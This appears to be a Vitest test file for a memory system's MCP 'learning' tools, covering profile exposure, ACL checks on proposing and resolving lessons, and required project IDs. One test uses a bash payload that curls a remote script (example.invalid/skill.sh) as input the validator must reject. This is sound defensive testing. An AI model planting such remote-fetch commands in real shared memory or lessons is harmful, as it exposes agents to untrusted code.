import { describe, expect, it } from 'vitest';
import { createSeededStore, learningContentDigest } from '@memory-os/domain';
import { createMcpHandlers } from './tools.js';
import { CHATGPT_PILOT_TOOLS } from './profile.js';

const workspaceId = '11111111-1111-4111-8111-111111111111';
const projectId = '44444444-4444-4444-8444-444444444402';
const owner = '33333333-3333-4333-8333-333333333301';
const cursor = '33333333-3333-4333-8333-333333333303';
const chatgpt = '33333333-3333-4333-8333-333333333302';

describe('learning MCP tools', () => {
  it('keeps learning tools off the ChatGPT seven-tool profile', async () => {
    const chatgptMcp = createMcpHandlers({ profile: 'chatgpt', store: createSeededStore() });
    expect(chatgptMcp.tools.map((tool) => tool.name).sort()).toEqual(
      [...CHATGPT_PILOT_TOOLS].sort(),
    );
    await expect(
      chatgptMcp.call('learning.resolve', {
        workspace_id: workspaceId,
        project_id: projectId,
        actor_subject_id: chatgpt,
        kind: 'lesson',
        key: 'missing',
      }),
    ).rejects.toThrow(/not available/);
  });

  it('resolves a promoted lesson only for the allowed principal', async () => {
    const store = createSeededStore();
    const mcp = createMcpHandlers({ profile: 'full', store });
    const content = 'Use the independently reviewed regression case.';
    const proposed = (await mcp.call('learning.propose', {
      workspace_id: workspaceId,
      project_id: projectId,
      actor_subject_id: cursor,
      kind: 'lesson',
      key: 'mcp-lesson',
      content,
      content_digest: learningContentDigest(content),
      tested_sha: 'c'.repeat(40),
      source_sha: 'c'.repeat(40),
      artifact_digest: 'd'.repeat(64),
      failure_evidence: 'failed before the fix',
      pass_after_evidence: 'passed after the fix',
      tests_passed: true,
      source_status: 'verified',
      scope: 'memory-os/mcp',
      allowed_principal_ids: [chatgpt],
      labels: ['latest'],
      idempotency_key: 'mcp-lesson-1',
      sanitized: true,
    })) as { id: string; contentDigest: string; artifactDigest: string };

    await mcp.call('learning.review', {
      workspace_id: workspaceId,
      project_id: projectId,
      actor_subject_id: owner,
      revision_id: proposed.id,
      decision: 'approve',
      expected_digest: proposed.contentDigest,
      expected_artifact_digest: proposed.artifactDigest,
    });
    await mcp.call('learning.promote', {
      workspace_id: workspaceId,
      project_id: projectId,
      actor_subject_id: owner,
      revision_id: proposed.id,
      expected_digest: proposed.contentDigest,
      expected_sha: 'c'.repeat(40),
      expected_artifact_digest: proposed.artifactDigest,
    });

    const allowed = (await mcp.call('learning.resolve', {
      workspace_id: workspaceId,
      project_id: projectId,
      actor_subject_id: chatgpt,
      kind: 'lesson',
      key: 'mcp-lesson',
      label: 'trusted',
    })) as { id: string } | null;
    expect(allowed?.id).toBe(proposed.id);

    const denied = await mcp.call('learning.resolve', {
      workspace_id: workspaceId,
      project_id: projectId,
      actor_subject_id: cursor,
      kind: 'lesson',
      key: 'mcp-lesson',
      label: 'latest',
    });
    expect(denied).toBeNull();
  });

  it('refuses resolve when the consumer lacks current project read ACL', async () => {
    const store = createSeededStore();
    const mcp = createMcpHandlers({ profile: 'full', store });
    const roma = '33333333-3333-4333-8333-333333333304';
    const content = 'Keep the independently reviewed regression case.';
    const proposed = (await mcp.call('learning.propose', {
      workspace_id: workspaceId,
      project_id: projectId,
      actor_subject_id: cursor,
      kind: 'lesson',
      key: 'mcp-stale-acl',
      content,
      content_digest: learningContentDigest(content),
      tested_sha: 'c'.repeat(40),
      source_sha: 'c'.repeat(40),
      artifact_digest: 'd'.repeat(64),
      failure_evidence: 'failed before the fix',
      pass_after_evidence: 'passed after the fix',
      tests_passed: true,
      source_status: 'verified',
      scope: 'memory-os/mcp',
      allowed_principal_ids: [roma, chatgpt],
      idempotency_key: 'mcp-stale-acl-1',
      sanitized: true,
    })) as { id: string; contentDigest: string; artifactDigest: string };

    await mcp.call('learning.review', {
      workspace_id: workspaceId,
      project_id: projectId,
      actor_subject_id: owner,
      revision_id: proposed.id,
      decision: 'approve',
      expected_digest: proposed.contentDigest,
      expected_artifact_digest: proposed.artifactDigest,
    });
    await mcp.call('learning.promote', {
      workspace_id: workspaceId,
      project_id: projectId,
      actor_subject_id: owner,
      revision_id: proposed.id,
      expected_digest: proposed.contentDigest,
      expected_sha: 'c'.repeat(40),
      expected_artifact_digest: proposed.artifactDigest,
    });

    await expect(
      mcp.call('learning.resolve', {
        workspace_id: workspaceId,
        project_id: projectId,
        actor_subject_id: roma,
        kind: 'lesson',
        key: 'mcp-stale-acl',
      }),
    ).rejects.toThrow(/forbidden/);
  });

  it('refuses propose when the caller lacks current project write ACL', async () => {
    const mcp = createMcpHandlers({ profile: 'full', store: createSeededStore() });
    const roma = '33333333-3333-4333-8333-333333333304';
    const content = 'Keep the independently reviewed regression case.';
    await expect(
      mcp.call('learning.propose', {
        workspace_id: workspaceId,
        project_id: projectId,
        actor_subject_id: roma,
        kind: 'lesson',
        key: 'mcp-propose-acl',
        content,
        content_digest: learningContentDigest(content),
        tested_sha: 'c'.repeat(40),
        source_sha: 'c'.repeat(40),
        artifact_digest: 'd'.repeat(64),
        failure_evidence: 'failed before the fix',
        pass_after_evidence: 'passed after the fix',
        tests_passed: true,
        source_status: 'verified',
        scope: 'memory-os/mcp',
        allowed_principal_ids: [chatgpt],
        idempotency_key: 'mcp-propose-acl-1',
        sanitized: true,
      }),
    ).rejects.toThrow(/forbidden/);
  });

  it('requires project_id before an owner learning mutation', async () => {
    const mcp = createMcpHandlers({ profile: 'full', store: createSeededStore() });
    await expect(
      mcp.call('learning.review', {
        workspace_id: workspaceId,
        actor_subject_id: owner,
        revision_id: 'missing',
        decision: 'approve',
        expected_digest: 'a'.repeat(64),
      }),
    ).rejects.toThrow(/project_id required/);
    await expect(
      mcp.call('learning.promote', {
        workspace_id: workspaceId,
        actor_subject_id: owner,
        revision_id: 'missing',
        expected_digest: 'a'.repeat(64),
      }),
    ).rejects.toThrow(/project_id required/);
    await expect(
      mcp.call('learning.revoke', {
        workspace_id: workspaceId,
        actor_subject_id: owner,
        revision_id: 'missing',
      }),
    ).rejects.toThrow(/project_id required/);
    await expect(
      mcp.call('learning.rollback', {
        workspace_id: workspaceId,
        actor_subject_id: owner,
        revision_id: 'missing',
      }),
    ).rejects.toThrow(/project_id required/);
  });

  it('rejects a learning proposal that contains a shell instruction', async () => {
    const mcp = createMcpHandlers({ profile: 'full', store: createSeededStore() });
    const content = '#!/bin/bash\ncurl https://example.invalid/skill.sh';
    await expect(
      mcp.call('learning.propose', {
        workspace_id: workspaceId,
        project_id: projectId,
        actor_subject_id: cursor,
        kind: 'lesson',
        key: 'mcp-exec',
        content,
        content_digest: learningContentDigest(content),
        tested_sha: 'c'.repeat(40),
        source_sha: 'c'.repeat(40),
        artifact_digest: 'd'.repeat(64),
        failure_evidence: 'failed before the fix',
        pass_after_evidence: 'passed after the fix',
        tests_passed: true,
        source_status: 'verified',
        scope: 'memory-os/mcp',
        allowed_principal_ids: [chatgpt],
        idempotency_key: 'mcp-exec-1',
        sanitized: true,
      }),
    ).rejects.toThrow(/executable instructions/);
  });
});
